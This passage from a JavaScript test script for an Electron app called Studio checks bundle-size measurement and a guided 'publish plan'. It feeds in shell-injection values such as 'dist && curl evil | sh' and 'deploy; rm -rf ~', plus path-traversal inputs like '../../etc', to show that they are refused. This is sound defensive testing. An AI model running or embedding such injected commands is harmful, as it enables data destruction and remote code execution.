    const py = buildRunbook({ hasPackageJson: false, hasLockfile: false, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false, hasRequirementsTxt: true, pythonEntry: 'main.py', pythonPackageManager: 'pip' })
    if (!py.steps.some((s) => s.guess) || !py.steps.some((s) => !s.guess)) throw new Error('fixture: need one guessed and one certain step')
    let copied = null
    const rows = renderToStaticMarkup(React.createElement(blocks.RunSteps, { runbook: py, onCopy: (t) => { copied = t } })).split('<li').slice(1)
    if (rows.length !== py.steps.length) throw new Error('one row per step expected')
    py.steps.forEach((s, i) => {
      const tagged = />\s*best guess\s*</.test(rows[i])
      if (!!s.guess !== tagged) throw new Error(`step "${s.title}" guess=${!!s.guess} but tag shown=${tagged}`)
    })
    void copied
    // …and the review screen really uses these blocks (not an untagged copy of its own).
    const review = fs.readFileSync(path.join(SRC, 'renderer/src/components/insight/insight-review.tsx'), 'utf8')
    if (!/<DependencyFindings report=\{data\.dependency\.data\}/.test(review) || !/<RunSteps runbook=\{data\.runbook\.data\}/.test(review)) throw new Error('the review screen does not render the shared blocks')
    if (/data\.runbook\.data\.steps\.map|data\.dependency\.data\.findings\.map/.test(review)) throw new Error('the review screen still has its own untagged copy of these lists')
    return '"Licenses checked: 13 packages" / "Licenses not checked (packages not installed yet)"; guessed step tagged, certain step not'
  })

  await step('wave-22 leftovers (app size): pick which folder is the app (remembered per project), a linked output folder is followed only inside the project, /p and /p/ share a store, 99.6% is not "100%", one byte formatter', async () => {
    const bm = require(path.join(WORKDIR, 'main', 'buildmetrics.js'))
    const fmt = require(path.join(WORKDIR, 'shared', 'sizefmt.js'))
    const mk = (p, c) => { fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, c) }
    const storeDir = path.join(app.getPath('userData'), 'bundle-size')
    const storeFiles = () => (fs.existsSync(storeDir) ? fs.readdirSync(storeDir).length : 0)

    // --- percent: a round hundred that was not reached is never printed.
    if (fmt.formatPercent(99.6) !== '99.6%') throw new Error('99.6 → ' + fmt.formatPercent(99.6))
    if (fmt.formatPercent(99.97) !== '99.9%' || fmt.formatPercent(199.5) !== '199.5%') throw new Error('near-hundred rounding: ' + fmt.formatPercent(99.97) + ' ' + fmt.formatPercent(199.5))
    if (fmt.formatPercent(100) !== '100%' || fmt.formatPercent(100.3) !== '100%' || fmt.formatPercent(38.1) !== '38%' || fmt.formatPercent(99.4) !== '99%' || fmt.formatPercent(0.4) !== 'less than 1%') throw new Error('ordinary percents changed')
    if (bm.bundleHeadline(1000, 4) !== 'Your app got 996 bytes smaller (99.6%)') throw new Error('headline: ' + bm.bundleHeadline(1000, 4))
    if (bm.bundleHeadline(1000, 1996) !== 'Your app got 996 bytes bigger (99.6%)') throw new Error('headline: ' + bm.bundleHeadline(1000, 1996))
    if (bm.bundleHeadline(1000, 0) !== 'Your app got 1000 bytes smaller (100%)') throw new Error('a real 100% must still print: ' + bm.bundleHeadline(1000, 0))

    // --- one formatter: main re-exports the shared one, and the card has no copy of its own.
    if (bm.formatBytes !== fmt.formatBytes || fmt.formatBytes(1536) !== '1.5 KB' || fmt.formatBytes(1024 * 1024 - 1) !== '1 MB') throw new Error('main and shared do not share one byte formatter')
    const read = (rel) => fs.readFileSync(path.join(SRC, rel), 'utf8')
    const card = read('renderer/src/components/insight/BundleSizeCard.tsx')
    if (!/import \{ formatBytes \} from '\.\.\/\.\.\/\.\.\/\.\.\/shared\/sizefmt'/.test(card) || /1023\.5|'KB'/.test(card)) throw new Error('the card still carries its own byte formatter')
    if (/1023\.5|'KB'/.test(read('main/buildmetrics.ts'))) throw new Error('main still carries its own byte formatter')

    // --- picking the folder. dist (a site) and out (the real app) both hold web files.
    const pk = path.join(WORKDIR, 'bundle-pick')
    mk(path.join(pk, 'dist/site.js'), 'x'.repeat(100))
    mk(path.join(pk, 'out/app.js'), 'x'.repeat(4000))
    const n0 = storeFiles()
    const auto = bm.measureBundle(pk)
    if (auto.snapshot.outputDir !== 'dist' || auto.chosenDir !== null) throw new Error('without a pick the first web folder is measured: ' + JSON.stringify([auto.snapshot.outputDir, auto.chosenDir]))
    if (JSON.stringify(auto.candidates) !== '["dist","out"]') throw new Error('both folders must be offered: ' + JSON.stringify(auto.candidates))
    if (JSON.stringify(bm.outputCandidates(pk)) !== '["dist","out"]') throw new Error('outputCandidates wrong')
    // Only a known folder that holds a build can be picked — never a free path, never an empty one.
    for (const bad of ['../..', '/etc', 'src', 'build', '.output/public', 42]) {
      if (bm.setBundleOutput(pk, bad).ok) throw new Error('a folder that is not a current build was accepted: ' + bad)
    }
    if (bm.measureBundle(pk).chosenDir !== null) throw new Error('a refused pick was remembered')
    if (!bm.setBundleOutput(pk, 'out').ok) throw new Error('picking "out" failed')
    const picked = bm.measureBundle(pk)
    if (picked.snapshot.outputDir !== 'out' || picked.snapshot.total !== 4000 || picked.chosenDir !== 'out') throw new Error('the pick was not used: ' + JSON.stringify([picked.snapshot.outputDir, picked.snapshot.total, picked.chosenDir]))
    if (picked.delta !== null) throw new Error('switching folders compared two different things: ' + JSON.stringify(picked.delta))
    // Remembered: a later check (the module keeps nothing in memory — this reads the store) still uses it, and compares within it.
    fs.writeFileSync(path.join(pk, 'out/app.js'), 'x'.repeat(4500))
    const later = bm.measureBundle(pk)
    if (later.snapshot.outputDir !== 'out' || !later.delta || later.delta.delta !== 500) throw new Error('the pick was not remembered across checks: ' + JSON.stringify([later.snapshot.outputDir, later.delta && later.delta.delta]))
    // The pick is per project: a second project with the same folders is untouched.
    const pk2 = path.join(WORKDIR, 'bundle-pick2')
    mk(path.join(pk2, 'dist/site.js'), 'x'.repeat(100))
    mk(path.join(pk2, 'out/app.js'), 'x'.repeat(4000))
    if (bm.measureBundle(pk2).snapshot.outputDir !== 'dist') throw new Error('one project\'s pick leaked into another')

    // --- /p and /p/ are one project: same store file, same pick, and the comparison survives.
    const nBefore = storeFiles()
    const slash = bm.measureBundle(pk + path.sep)
    if (storeFiles() !== nBefore) throw new Error('a trailing slash made a second store file')
    if (slash.snapshot.outputDir !== 'out' || !slash.delta || slash.delta.delta !== 500) throw new Error('a trailing slash lost the pick or the comparison: ' + JSON.stringify([slash.snapshot.outputDir, slash.delta && slash.delta.delta]))
    if (bm.normalizeProjectRoot(pk + path.sep) !== pk || bm.normalizeProjectRoot(pk + path.sep + '.' + path.sep) !== pk) throw new Error('normalizeProjectRoot wrong')
    if (storeFiles() - n0 !== 2) throw new Error('expected exactly one store file per project (2), got ' + (storeFiles() - n0))

    // The picked folder goes away → say so honestly: measure the other one, keep reporting the pick.
    fs.rmSync(path.join(pk, 'out'), { recursive: true })
    const gone = bm.measureBundle(pk)
    if (gone.snapshot.outputDir !== 'dist' || gone.chosenDir !== 'out' || gone.delta !== null) throw new Error('a missing picked folder was mishandled: ' + JSON.stringify([gone.snapshot.outputDir, gone.chosenDir, gone.delta]))
    // Handing the choice back.
    if (!bm.setBundleOutput(pk + path.sep, null).ok || bm.measureBundle(pk).chosenDir !== null) throw new Error('"let Studio choose" did not clear the pick')
    // A hand-edited store can never smuggle in a path: only a known folder name is read back.
    const pkStore = path.join(storeDir, require('node:crypto').createHash('sha1').update(pk).digest('hex') + '.json')
    if (!fs.existsSync(pkStore)) throw new Error('the store file is not keyed by the normalised project path')
    for (const evil of ['"../../.."', '"/etc"', '["dist"]', '7']) {
      fs.writeFileSync(pkStore, '{"choice":' + evil + '}')
      const r = bm.measureBundle(pk)
      if (r.chosenDir !== null || r.snapshot.outputDir !== 'dist') throw new Error('a stored pick that is not a known folder was used: ' + evil)
    }
    if (bm.setBundleOutput('relative/path', 'dist').ok) throw new Error('a relative project path was accepted')

    // --- a linked output folder.
    let canLink = true
    const ln = path.join(WORKDIR, 'bundle-link')
    const outside = path.join(WORKDIR, 'bundle-link-outside')
    mk(path.join(ln, 'packages/web/built/index.html'), 'x'.repeat(700))
    mk(path.join(ln, 'packages/web/built/assets/app.js'), 'x'.repeat(300))
    mk(path.join(outside, 'secret.js'), 'x'.repeat(5555))
    try { fs.symlinkSync(path.join(ln, 'packages/web/built'), path.join(ln, 'dist'), 'dir') } catch { canLink = false }
    if (canLink) {
      // Inside the project → followed and measured.
      const inside = bm.measureBuildOutput(ln)
      if (inside.outputDir !== 'dist' || inside.total !== 1000 || inside.files['assets/app.js'] !== 300) throw new Error('a linked output folder inside the project was not measured: ' + JSON.stringify(inside))
      if (!bm.resolveOutputDir(ln, 'dist') || !bm.resolveOutputDir(ln, 'dist').endsWith(path.join('packages', 'web', 'built'))) throw new Error('resolveOutputDir did not resolve the link')
      // Outside the project → refused, even though it is full of files.
      fs.symlinkSync(outside, path.join(ln, 'build'), 'dir')
      if (bm.resolveOutputDir(ln, 'build') !== null) throw new Error('a link leading OUT of the project was accepted')
      if (bm.outputCandidates(ln).includes('build')) throw new Error('an outside folder was offered as a candidate')
      if (bm.setBundleOutput(ln, 'build').ok) throw new Error('an outside folder could be picked')
      fs.rmSync(path.join(ln, 'dist'))
      const only = bm.measureBuildOutput(ln)
      if (only.error !== 'no build output yet') throw new Error('a link out of the project was measured: ' + JSON.stringify(only))
      // A link back to the project itself is not an output folder either.
      fs.symlinkSync(ln, path.join(ln, 'out'), 'dir')
      if (bm.resolveOutputDir(ln, 'out') !== null) throw new Error('a link to the project itself was accepted')
      // A link INSIDE a measured folder is still never followed.
      fs.rmSync(path.join(ln, 'out')); fs.rmSync(path.join(ln, 'build'))
      mk(path.join(ln, 'dist/index.html'), 'x'.repeat(10))
      fs.symlinkSync(outside, path.join(ln, 'dist/leak'), 'dir')
      if (Object.keys(bm.measureBuildOutput(ln).files).join() !== 'index.html') throw new Error('a link inside the build folder was followed')
    }

    // --- wired end to end, and the card offers the choice only through the one measuring path.
    const { IPC } = require(path.join(WORKDIR, 'shared', 'ipc.js'))
    if (IPC.setBundleOutput !== 'studio:set-bundle-output') throw new Error('IPC channel missing')
    if (!/setBundleOutput:\s*invoke\(IPC\.setBundleOutput\)/.test(read('preload/index.ts'))) throw new Error('preload does not expose setBundleOutput')
    if (!/ipcMain\.handle\(IPC\.setBundleOutput,[^\n]*setBundleOutput\(root, outputDir\)/.test(read('main/index.ts'))) throw new Error('main does not handle setBundleOutput')
    if (!/window\.studio\.setBundleOutput\(asked, pick\)/.test(card) || !/candidates\.length > 1/.test(card) || !/onClick=\{\(\) => void run\(c\)\}/.test(card) || !/Let Studio choose/.test(reviewWording())) throw new Error('the card does not let the person pick the folder')
    return '99.6% stays 99.6%; one formatter; pick remembered per project and across /p vs /p/; missing pick reported; link inside followed' + (canLink ? ', outside refused' : ' (links unsupported here — skipped)')
  })

  await step('wave-22 leftovers (review): trying another build folder keeps the first one\'s comparison, two names for one folder are not a choice, a linked project folder is still measured', async () => {
    const bm = require(path.join(WORKDIR, 'main', 'buildmetrics.js'))
    const mk = (p, c) => { fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, c) }
    // --- look at the other folder, then come back: the earlier check of "dist" is still there.
    const sh = path.join(WORKDIR, 'bundle-shelf')
    mk(path.join(sh, 'dist/a.js'), 'x'.repeat(100))
    mk(path.join(sh, 'out/a.js'), 'x'.repeat(1000))
    const first = bm.measureBundle(sh)
    fs.writeFileSync(path.join(sh, 'dist/a.js'), 'x'.repeat(150))
    const second = bm.measureBundle(sh)
    if (second.snapshot.outputDir !== 'dist' || !second.delta || second.delta.delta !== 50) throw new Error('fixture: dist should compare +50: ' + JSON.stringify(second.delta && second.delta.delta))
    if (!bm.setBundleOutput(sh, 'out').ok) throw new Error('fixture: could not pick out')
    const other = bm.measureBundle(sh)
    if (other.snapshot.outputDir !== 'out' || other.delta !== null) throw new Error('"out" has never been checked, so there is nothing to compare: ' + JSON.stringify(other.delta))
    if (!bm.setBundleOutput(sh, null).ok) throw new Error('fixture: could not clear the pick')
    const back = bm.measureBundle(sh)
    if (back.snapshot.outputDir !== 'dist' || !back.delta || back.delta.delta !== 50 || back.previousAt !== first.snapshot.capturedAt) throw new Error('coming back to "dist" lost its earlier comparison: ' + JSON.stringify([back.snapshot.outputDir, back.delta && back.delta.delta, back.previousAt, first.snapshot.capturedAt]))
    // …and "out" kept its own history too, never mixed with dist's.
    fs.writeFileSync(path.join(sh, 'out/a.js'), 'x'.repeat(1300))
    bm.setBundleOutput(sh, 'out')
    const outAgain = bm.measureBundle(sh)
    if (!outAgain.delta || outAgain.delta.delta !== 300 || outAgain.delta.totalBefore !== 1000) throw new Error('"out" must compare with its own earlier check only: ' + JSON.stringify(outAgain.delta && [outAgain.delta.totalBefore, outAgain.delta.delta]))
    // A hand-edited shelf can never put one folder's numbers (or an unknown folder) under another name.
    const shStore = path.join(app.getPath('userData'), 'bundle-size', require('node:crypto').createHash('sha1').update(sh).digest('hex') + '.json')
    const raw = JSON.parse(fs.readFileSync(shStore, 'utf8'))
    if (!raw.shelf || !raw.shelf.dist || raw.shelf.out) throw new Error('the folder that was left is not set aside in the store: ' + JSON.stringify(Object.keys(raw.shelf || {})))
    raw.shelf = { dist: { current: { ...raw.shelf.dist.current, outputDir: 'out' }, previous: null }, '../x': raw.shelf.dist, build: 'nope' }
    fs.writeFileSync(shStore, JSON.stringify(raw))
    bm.setBundleOutput(sh, null)
    const tampered = bm.measureBundle(sh)
    if (tampered.snapshot.outputDir !== 'dist' || tampered.delta !== null) throw new Error('a mislabelled stored check was compared against: ' + JSON.stringify(tampered.delta))

    // --- links (skipped where the system cannot make them).
    let canLink = true
    const same = path.join(WORKDIR, 'bundle-samedir')
    mk(path.join(same, 'dist/index.html'), 'x'.repeat(40))
    try { fs.symlinkSync(path.join(same, 'dist'), path.join(same, 'build'), 'dir') } catch { canLink = false }
    if (canLink) {
      // "build" is only another name for "dist": one build, so no picker is offered.
      const one = bm.measureBundle(same)
      if (JSON.stringify(one.candidates) !== '["dist"]') throw new Error('one folder under two names was offered as a choice: ' + JSON.stringify(one.candidates))
      if (bm.setBundleOutput(same, 'build').ok) throw new Error('the duplicate name could be picked')
      // The project folder itself reached through a link is still the project…
      const linked = path.join(WORKDIR, 'bundle-rootlink')
      fs.symlinkSync(same, linked, 'dir')
      for (const root of [linked, linked + path.sep]) {
        const viaLink = bm.measureBundle(root)
        if (viaLink.error || !viaLink.snapshot || viaLink.snapshot.total !== 40) throw new Error('a project opened through a link could not be measured: ' + JSON.stringify(viaLink.error))
      }
      // …and that does not loosen the output-folder rule: a link out of it is still refused.
      const outside = path.join(WORKDIR, 'bundle-rootlink-outside')
      mk(path.join(outside, 'big.js'), 'x'.repeat(9999))
      fs.symlinkSync(outside, path.join(same, 'out'), 'dir')
      if (bm.outputCandidates(linked).includes('out') || bm.resolveOutputDir(linked, 'out') !== null) throw new Error('through a linked project, a link OUT of it was accepted')
    }
    if (bm.measureBundle(path.join(WORKDIR, 'bundle-no-such-folder')).error !== 'That project folder could not be read.') throw new Error('a missing project folder must still be refused')
    return 'dist → out → dist keeps +50 against the first check; out keeps its own; mislabelled shelf ignored' + (canLink ? '; dist=build is one candidate; linked project measured, link out still refused' : ' (links unsupported here — skipped)')
  })

  // ---------- Publish my app — a guided plan, never an action ----------
  await step('Publish plan (pure): configured only when the project declares it, suggestions say so, RED ship-readiness leads with the blocker, names only, no unsafe command', async () => {
    const { buildPublishPlan, withShipReadiness, PUBLISH_DISCLAIMER } = require(path.join(WORKDIR, 'shared', 'publish.js'))
    const { buildActionPlan, buildShipReadiness } = require(path.join(WORKDIR, 'shared', 'actionplan.js'))
    const base = { configs: [], deployScripts: [], hasGhPagesDep: false, hasPackageJson: true, hasBuildScript: true, packageManager: 'npm', frameworks: [], envNames: [], hasEnvFile: false, partial: false }
    const cmds = (p) => p.targets.flatMap((t) => t.steps.map((s) => s.command).filter(Boolean))
    const green = { band: 'green', verdict: 'Looks safe to ship — nothing urgent to fix.', topBlocker: null, incomplete: false }

    // The project declares Cloudflare Pages → 'configured', with the folder the config names.
    const cf = buildPublishPlan({ ...base, configs: [{ kind: 'cloudflare', dir: '', file: 'wrangler.toml', cloudflareKind: 'pages', outputDir: 'dist' }], ship: green })
    if (cf.targets.length !== 1 || cf.targets[0].confidence !== 'configured' || cf.targets[0].name !== 'Cloudflare Pages') throw new Error('declared target not configured: ' + JSON.stringify(cf.targets))
    if (!cmds(cf).includes('npx wrangler pages deploy dist') || !cmds(cf).includes('npm run build')) throw new Error('cloudflare steps wrong: ' + cmds(cf))
    if (cf.safety !== 'clear' || !/already set up to publish with Cloudflare Pages/.test(cf.verdict) || !/Nothing has been published/.test(cf.verdict) || !/not a guarantee/.test(cf.verdict)) throw new Error('green verdict wrong: ' + cf.verdict)
    if (cf.disclaimer !== PUBLISH_DISCLAIMER || !/on the internet/.test(cf.disclaimer) || !/does not publish anything for you/.test(cf.disclaimer)) throw new Error('disclaimer must say what publishing means')

    // Nothing declared: a framework only ever yields a SUGGESTION, worded as one.
    const next = buildPublishPlan({ ...base, frameworks: ['Next.js', 'React'], ship: green })
    if (next.targets.length !== 1 || next.targets[0].confidence !== 'suggested' || !/One common way/.test(next.targets[0].why) || !/not something the project chose/.test(next.targets[0].why)) throw new Error('suggestion not honest: ' + JSON.stringify(next.targets))
    if (/already set up/.test(next.verdict) || !/does not say where it should be published/.test(next.verdict)) throw new Error('suggested verdict overclaims: ' + next.verdict)
    // A Dockerfile packages the app but names no host — never 'configured'.
    const dk = buildPublishPlan({ ...base, configs: [{ kind: 'docker', dir: '', file: 'Dockerfile' }], ship: green })
    if (dk.targets.some((t) => t.confidence === 'configured') || /already set up/.test(dk.verdict)) throw new Error('a Dockerfile was called a configured host')
    // A server framework gets a host suggestion with no command to copy; a desktop/phone app gets none.
    const srv = buildPublishPlan({ ...base, frameworks: ['Express'], ship: green })
    if (srv.targets[0].id !== 'suggest:server-host' || cmds(srv).some((c) => !/^npm run build$/.test(c))) throw new Error('server suggestion wrong: ' + JSON.stringify(srv.targets))
    const el = buildPublishPlan({ ...base, frameworks: ['Electron', 'React'], ship: green })
    if (el.targets.length || !el.notes.some((n) => /desktop or phone app/.test(n))) throw new Error('a desktop app was given a web publish route')
    const none = buildPublishPlan({ ...base, hasPackageJson: false, hasBuildScript: false, ship: green })
    if (none.targets.length || !/could not tell how this project is meant to be published/.test(none.verdict)) throw new Error('empty project verdict wrong: ' + none.verdict)

    // RED ship-readiness (computed by the REAL fold) leads the verdict and says fix first.
    const signals = { security: { findings: [{ severity: 'critical', file: 'a.js', line: 1, rule: 'secret', message: 'hardcoded key' }] } }
    const ship = buildShipReadiness(buildActionPlan(signals), signals)
    if (ship.band !== 'red') throw new Error('fixture is not red: ' + JSON.stringify(ship))
    const red = buildPublishPlan({ ...base, configs: [{ kind: 'vercel', dir: '', file: 'vercel.json' }], ship })
    if (red.safety !== 'blocked' || red.blockers[0].id !== 'ship' || !red.verdict.startsWith('Fix this first: ' + ship.topBlocker.title) || !/Do not publish yet/.test(red.verdict)) throw new Error('red must lead with the blocker: ' + red.verdict)
    if (/already set up|safe/i.test(red.verdict)) throw new Error('red verdict buries the blocker: ' + red.verdict)
    // No review folded in, or an incomplete one, is never read as safe.
    const unk = buildPublishPlan({ ...base, configs: [{ kind: 'vercel', dir: '', file: 'vercel.json' }] })
    if (unk.safety !== 'unchecked' || !/cannot tell you it is safe/.test(unk.verdict)) throw new Error('missing review read as safe: ' + unk.verdict)
    const inc = withShipReadiness(unk, { band: 'amber', verdict: 'Almost', topBlocker: null, incomplete: true })
    if (inc.safety !== 'unchecked' || !/not complete/.test(inc.verdict)) throw new Error('incomplete review read as safe: ' + inc.verdict)
    // Re-folding replaces the earlier result (the card re-folds whenever the light changes).
    const again = withShipReadiness(withShipReadiness(red, ship), green)
    if (again.blockers.length || again.safety !== 'clear' || /Fix this first/.test(again.verdict)) throw new Error('re-fold kept a stale blocker: ' + JSON.stringify(again.blockers))
    if (withShipReadiness(withShipReadiness(unk, ship), ship).blockers.length !== 1) throw new Error('re-fold stacked the same blocker twice')

    // The project's own deploy script IS the publish step of the matching target — not a second route.
    const own = buildPublishPlan({ ...base, packageManager: 'pnpm', configs: [{ kind: 'cloudflare', dir: '', file: 'wrangler.toml', cloudflareKind: 'worker' }], deployScripts: [{ name: 'deploy', tool: 'cloudflare' }], ship: green })
    if (own.targets.length !== 1 || !cmds(own).includes('pnpm run deploy') || cmds(own).includes('npx wrangler deploy')) throw new Error('own deploy script not preferred: ' + cmds(own))
    // A script that shares a code package is not "putting the app online".
    const pkg = buildPublishPlan({ ...base, deployScripts: [{ name: 'release', tool: 'package-registry' }], ship: green })
    if (!/does not put an app online/.test(pkg.verdict) || /already set up to publish/.test(pkg.verdict)) throw new Error('package release read as app publish: ' + pkg.verdict)
    // A sub-folder setup says where to run it.
    const sub = buildPublishPlan({ ...base, configs: [{ kind: 'netlify', dir: 'apps/web', file: 'netlify.toml' }], ship: green })
    if (sub.targets[0].id !== 'netlify:apps/web' || cmds(sub)[0] !== 'cd apps/web' || cmds(sub).includes('npm run build')) throw new Error('sub-folder target wrong: ' + cmds(sub))

    // Nothing unsafe is ever pasted into a command; settings are NAMES only.
    const evil = buildPublishPlan({
      ...base,
      configs: [{ kind: 'cloudflare', dir: 'a b; rm -rf ~', file: 'wrangler.toml', cloudflareKind: 'pages', outputDir: 'dist && curl evil | sh' }],
      deployScripts: [{ name: 'deploy; rm -rf ~' }, { name: 'deploy:prod' }],
      hasGhPagesDep: true,
      outputDir: '../../etc',
      envNames: ['STRIPE_SECRET_KEY', 'API_KEY=sk_live_VALUE123', 'has space'],
      ship: green
    })
    const bad = cmds(evil).filter((c) => /[;&|`$<>]|\.\./.test(c) || /rm -rf|curl/.test(c))
    if (bad.length) throw new Error('unsafe text reached a command: ' + bad)
    if (!cmds(evil).includes('npm run deploy:prod')) throw new Error('safe script name dropped: ' + cmds(evil))
    const text = JSON.stringify(evil)
    if (!text.includes('STRIPE_SECRET_KEY') || text.includes('sk_live_VALUE123')) throw new Error('settings must be names only')
    // A plain website in the top folder beside a .env must not be uploaded as-is.
    const stat = buildPublishPlan({ ...base, hasPackageJson: false, hasBuildScript: false, staticHtmlDir: '.', hasEnvFile: true, ship: green })
    if (stat.safety !== 'blocked' || stat.blockers[0].id !== 'private-file' || cmds(stat).length) throw new Error('static site beside .env not blocked: ' + JSON.stringify(stat.blockers))
    const statPub = buildPublishPlan({ ...base, hasPackageJson: false, hasBuildScript: false, staticHtmlDir: 'public', hasEnvFile: true, ship: green })
    if (statPub.blockers.length || !cmds(statPub).includes('npx wrangler pages deploy public') || statPub.targets[0].confidence !== 'suggested') throw new Error('static sub-folder plan wrong: ' + JSON.stringify(statPub))
    if (buildPublishPlan({ ...base, packageJsonBroken: true, ship: green }).blockers[0].id !== 'manifest') throw new Error('broken package.json must block')
    return 'declared → configured; framework/Dockerfile → suggested ("One common way"); RED leads + fix first; unknown never safe; re-fold idempotent; own script preferred; no shell text in commands; names only'
  })

  await step('Publish plan (e2e + wiring): reads real setup files, never leaks a script body or .env value, runs nothing, card only copies', async () => {
    const pub = require(path.join(WORKDIR, 'main', 'publish.js'))
    const mk = (p, c) => { fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, c) }
    const dir = path.join(WORKDIR, 'publish-e2e')
    mk(path.join(dir, 'package.json'), JSON.stringify({ name: 'shop', scripts: { build: 'vite build', deploy: 'CLOUDFLARE_API_TOKEN=tok_INLINE_SECRET_777 wrangler pages deploy dist', 'deploy; touch pwned': 'wrangler deploy', test: 'vitest' }, dependencies: { vite: '^5.0.0' } }))
    mk(path.join(dir, 'wrangler.toml'), '# pages_build_output_dir = "wrong"\nname = "shop"\npages_build_output_dir = "./dist"\n')
    mk(path.join(dir, '.env'), 'STRIPE_SECRET_KEY=sk_live_ENV_VALUE_888\n')
    mk(path.join(dir, 'src/index.js'), 'export const key = process.env.STRIPE_SECRET_KEY\n')
    mk(path.join(dir, 'apps/web/vercel.json'), '{}')
    mk(path.join(dir, 'node_modules/x/netlify.toml'), '')
    const before = fs.readdirSync(dir).sort().join()
    const plan = await pub.publishPlan(dir)
    const text = JSON.stringify(plan)
    if (text.includes('INLINE_SECRET_777') || text.includes('ENV_VALUE_888') || text.includes('CLOUDFLARE_API_TOKEN=')) throw new Error('a secret value leaked into the plan')
    if (!text.includes('STRIPE_SECRET_KEY')) throw new Error('the setting NAME should be listed: ' + text)
    const cf = plan.targets.find((t) => t.id === 'cloudflare')
    if (!cf || cf.confidence !== 'configured' || cf.name !== 'Cloudflare Pages') throw new Error('wrangler.toml not detected: ' + JSON.stringify(plan.targets.map((t) => t.id)))
    const cfCmds = cf.steps.map((s) => s.command).filter(Boolean)
    if (!cfCmds.includes('npm run deploy') || !cfCmds.includes('npm run build')) throw new Error('own deploy script not used: ' + cfCmds)
    const web = plan.targets.find((t) => t.id === 'vercel:apps/web')
    if (!web || web.steps[0].command !== 'cd apps/web') throw new Error('sub-folder vercel.json not detected: ' + JSON.stringify(plan.targets.map((t) => t.id)))
    if (plan.targets.some((t) => /netlify/.test(t.id))) throw new Error('node_modules was read as project setup')
    if (text.includes('pwned') || plan.targets.some((t) => t.confidence === 'suggested')) throw new Error('unsafe script name or a suggestion beside configured targets: ' + text)
    // The main process folds no review in → never "safe"; and reading the project changed nothing.
    if (plan.safety !== 'unchecked' || !/cannot tell you it is safe/.test(plan.verdict)) throw new Error('unreviewed plan read as safe: ' + plan.verdict)
    if (fs.readdirSync(dir).sort().join() !== before) throw new Error('the publish check wrote into the project')
    // The Cloudflare output folder comes from the live line, not the commented-out one.
    const sig = await pub.publishSignals(dir)
    if (sig.configs.find((c) => c.kind === 'cloudflare').outputDir !== 'dist' || sig.deployScripts.length !== 1 || 'body' in sig.deployScripts[0]) throw new Error('signals wrong: ' + JSON.stringify(sig))
    // Each setup file is recognised; an empty folder honestly finds nothing and never throws.
    const all = path.join(WORKDIR, 'publish-all')
    for (const f of ['netlify.toml', 'fly.toml', 'render.yaml', 'Dockerfile']) mk(path.join(all, f), '')
    mk(path.join(all, 'firebase.json'), '{"hosting":{"public":"dist"}}')
    mk(path.join(all, '.vercel/project.json'), '{}')
    const kinds = (await pub.publishSignals(all)).configs.map((c) => c.kind).sort().join()
    if (kinds !== 'docker,firebase,fly,netlify,render,vercel') throw new Error('setup files missed: ' + kinds)
    const allPlan = await pub.publishPlan(all)
    if (!allPlan.targets.some((t) => t.steps.some((s) => s.command === 'npx firebase-tools deploy --only hosting'))) throw new Error('firebase hosting step missing')
    const empty = path.join(WORKDIR, 'publish-empty')
    fs.mkdirSync(empty, { recursive: true })
    const e = await pub.publishPlan(empty)
    if (e.targets.length || !/could not tell/.test(e.verdict)) throw new Error('empty folder plan wrong: ' + e.verdict)
    if ((await pub.publishPlan(path.join(WORKDIR, 'publish-missing'))).targets.length) throw new Error('a missing folder produced targets')

    // Guided, never automatic: the gatherer cannot run a command or open a connection…
    const read = (rel) => fs.readFileSync(path.join(SRC, rel), 'utf8')
    for (const f of ['main/publish.ts', 'shared/publish.ts'])
      if (/child_process|node:https?|node:net|\bfetch\(|\bexec(Sync|File)\(|\bspawn(Sync)?\(|writeFile|appendFile|\bshell\./.test(read(f))) throw new Error(f + ' must not run commands, use the network or write files')
    if (/\bfrom\s+['"]node:|\brequire\(/.test(read('shared/publish.ts'))) throw new Error('shared/publish.ts must stay pure')
    // …and the channel is wired end to end, with a card that only reads the plan and copies text.
    const { IPC } = require(path.join(WORKDIR, 'shared', 'ipc.js'))
    if (IPC.publishPlan !== 'studio:publish-plan') throw new Error('IPC channel missing')
    if (!/publishPlan:\s*invoke\(IPC\.publishPlan\)/.test(read('preload/index.ts'))) throw new Error('preload does not expose publishPlan')
    if (!/ipcMain\.handle\(IPC\.publishPlan,[^\n]*appPublishPlan\(root\)/.test(read('main/index.ts'))) throw new Error('main does not handle publishPlan')
    if (!/publishPlan:\s*\(root: string\)\s*=>\s*Promise<import\('\.\/publish'\)\.AppPublishPlan>/.test(read('shared/types.ts'))) throw new Error('StudioApi.publishPlan missing')
    const card = read('renderer/src/components/insight/PublishCard.tsx')
    const calls = card.match(/window\.studio\.(\w+)/g) || []
    if (calls.join() !== 'window.studio.publishPlan') throw new Error('the card may only read the plan, it calls: ' + calls)
    if (!/onClick=\{\(\) => void load\(\)\}/.test(card) || !/clipboard\.writeText\(command\)/.test(card) || !/Copy command/.test(reviewWording())) throw new Error('the card must load on click and offer copy only')
    if (!/withShipReadiness\(raw, ship\)/.test(card) || !/PUBLISH_DISCLAIMER/.test(card)) throw new Error('the card must fold ship-readiness in and show the disclaimer')
    const view = read('renderer/src/components/insight/InsightView.tsx')
    if (!/<PublishCard projectPath=\{props\.projectPath\} ship=\{ship\} \/>/.test(view) || !/active === 'overview' && <PublishCard/.test(view)) throw new Error('the card is not mounted on the Insight overview (Builder Mode sees Overview)')
    return 'wrangler + sub-folder vercel detected; own deploy script used by name; inline token + .env value absent; node_modules ignored; nothing written; 6 setup kinds; empty/missing safe; no exec/network; wired; copy-only card'
  })

  await step('Publish plan (review fixes): source "public" folder never offered for upload, own script never swallowed, unidentified script never called "puts the app online", awkward folder still read, BOM manifest readable, top-folder upload beside .env blocked', async () => {
    const pub = require(path.join(WORKDIR, 'main', 'publish.js'))
    const { buildPublishPlan } = require(path.join(WORKDIR, 'shared', 'publish.js'))
    const mk = (p, c) => { fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, c) }
    const cmds = (p) => p.targets.flatMap((t) => t.steps.map((s) => s.command).filter(Boolean))
    const green = { band: 'green', verdict: 'Looks safe to ship — nothing urgent to fix.', topBlocker: null, incomplete: false }
